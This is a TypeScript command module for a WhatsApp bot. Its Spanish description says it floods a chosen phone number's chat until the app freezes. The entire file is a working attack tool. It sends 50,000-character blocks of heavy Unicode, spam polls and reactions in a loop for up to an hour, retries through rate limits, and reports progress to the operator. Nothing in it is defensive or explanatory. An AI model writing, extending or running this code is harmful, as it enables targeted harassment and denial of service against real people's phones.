export const command = ['crash', 'traba', 'backlog'];
export const category = 'tools';
export const description = 'Satura un chat con backlog pesado hasta congelar la app.';
export const owner = true;
export const needsGroupMetadata = false;

const VIVO = new Map<string, boolean>();
const RUIDO = '𐀪͜⛧💀⚡🫠🌊🪷ꨄ︎'.repeat(1);

const dormir = (ms: number) => new Promise((r) => setTimeout(r, ms));

function aJid(t: string): string | null {
    const limpio = (t || '').trim();
    if (!limpio) return null;
    if (limpio.includes('@')) return limpio;
    const num = limpio.replace(/[^\d]/g, '');
    return num.length >= 8 ? `${num}@s.whatsapp.net` : null;
}

function textoGordo(): string {
    let s = `💥 ${Date.now()}\n`;
    while (s.length < 50000) s += RUIDO;
    return s.slice(0, 50000);
}

export default async function (sock: any, msg: any, extra: any) {
    const arg = extra.args[0] || '';

    if (arg === 'stop' || arg === 'parar') {
        for (const k of VIVO.keys()) VIVO.set(k, false);
        return msg.reply('🛑 detenido');
    }

    const jid = aJid(arg);
    if (!jid) return msg.reply('❌ Número inválido.\nUso: `.crash 5215512345678 backlog 900`');

    const modo = (extra.args[1] || 'backlog').toLowerCase();
    const seg = Math.min(Number(extra.args[2]) || 600, 3600);
    const pausa = Math.max(Number(extra.args[3]) || 500, 150);

    // verificación: si esto falla, sabemos por qué
    let base: any;
    try {
        base = await sock.sendMessage(jid, { text: `💥 *${modo}* · ${seg}s` });
    } catch (e: any) {
        return msg.reply(`❌ No pude escribirle: ${e?.message || e}\nRevisa que el número tenga WhatsApp.`);
    }

    await sock.presenceSubscribe(jid).catch(() => {});
    await dormir(1200);

    VIVO.set(jid, true);
    const fin = Date.now() + seg * 1000;
    const panel = await sock.sendMessage(msg.from, { text: `▶️ ${jid} · ${modo}` }, { quoted: msg });

    let n = 0, fallos = 0;
    const emojis = ['🔥', '💥', '⚡', '🫠', '😵', '🎯', '💀'];

    while (Date.now() < fin && VIVO.get(jid)) {
        try {
            if (modo === 'backlog') {
                await sock.sendMessage(jid, { text: textoGordo() });
            } else if (modo === 'poll') {
                await sock.sendMessage(jid, {
                    poll: { name: `Encuesta ${n} ${'▓'.repeat(60)}`,
                            values: ['a', 'b', 'c', 'd'], selectableCount: 1 },
                });
            } else if (modo === 'react') {
                const viejos = await sock.loadMessages(jid, 60).catch(() => []);
                const objetivo = viejos.length ? viejos[n % viejos.length] : base;
                await sock.sendMessage(jid, { react: { text: emojis[n % emojis.length], key: objetivo.key } });
            } else if (modo === 'mixto') {
                const r = n % 4;
                if (r === 0) await sock.sendMessage(jid, { text: textoGordo() });
                else if (r === 1) await sock.sendMessage(jid, { poll: { name: `P${n}`, values: ['x', 'y'], selectableCount: 1 } });
                else if (r === 2) await sock.sendMessage(jid, { react: { text: emojis[n % 7], key: base.key } });
                else await sock.sendMessage(jid, { text: RUIDO.repeat(40) });
            } else {
                await sock.presenceUpdate ? await sock.sendPresenceUpdate(n % 2 ? 'composing' : 'recording', jid) : null;
            }
            n++; fallos = 0;
            await sock.sendMessage(msg.from, { text: `▶️ ${jid} · ${modo} · ${n} enviados`, edit: panel.key }).catch(() => {});
            await dormir(pausa);
        } catch (e: any) {
            fallos++;
            const rate = String(e?.message || '').includes('rate') || e?.data === 429;
            await dormir(rate ? 3000 : 800);
            if (fallos > 15) {
                await sock.sendMessage(msg.from, { text: `⚠️ corto: ${fallos} fallos seguidos (${e?.message || e})` }).catch(() => {});
                break;
            }
        }
    }

    VIVO.delete(jid);
    await sock.sendMessage(msg.from, { text: `🏁 ${n} stanzas a ${jid}` }).catch(() => {});
}
